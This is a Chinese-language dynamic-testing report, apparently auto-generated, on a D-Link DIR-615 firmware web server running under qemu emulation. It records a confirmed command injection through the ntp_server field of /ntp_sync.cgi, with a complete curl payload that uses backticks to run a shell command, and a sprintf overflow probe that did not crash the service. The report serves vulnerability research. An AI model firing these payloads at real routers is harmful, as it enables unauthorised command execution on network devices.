# 动态验证（待人工复核）

- 目标：`/home/vboxuser/dir615r-work/rootfs/sbin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全；
> `auth-required` 表示被登录页/401/403 挡住，请求没进入业务 handler。

## 链 2 · `sub_411EC4` → system[ci]

- 结论：**动态崩溃**
- 源：get_cgi(ntp_server) · via `v9` · 端点 `/ntp_sync.cgi`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `ntp_server` = `html_response_…（152B）` | 崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/ntp_sync.cgi" -H "Content-Type: application/x-www-form-urlencoded" -H "Host: 192.168.0.1:80" -H "Connection: close" --data "ntp_server=html_response_page%3Dtools_time.asp%26html_response_return_page%3Dtools_time.asp%26ntp_period%3D60%26ntp_server%3D%2560%252Fbin%252Fecho%2BPWNED%253E%252Ftmp%252Fd615_ntp_marker%2560"
```

## 链 0 · `sub_411EC4` → sprintf[bof]

- 结论：**未打出崩溃**
- 源：get_cgi(ntp_server) · via `v4` · 端点 `/ntp_sync.cgi`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `ntp_server` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `ntp_server` = `AAAAAAAAAAAAAA…（200B）` | 未崩溃 |  |
| `ntp_server` = `AAAAAAAAAAAAAA…（512B）` | 未崩溃 |  |
| `ntp_server` = `AAAAAAAAAAAAAA…（1024B）` | 未崩溃 |  |
| `ntp_server` = `AAAAAAAAAAAAAA…（2048B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/ntp_sync.cgi" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "ntp_server=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

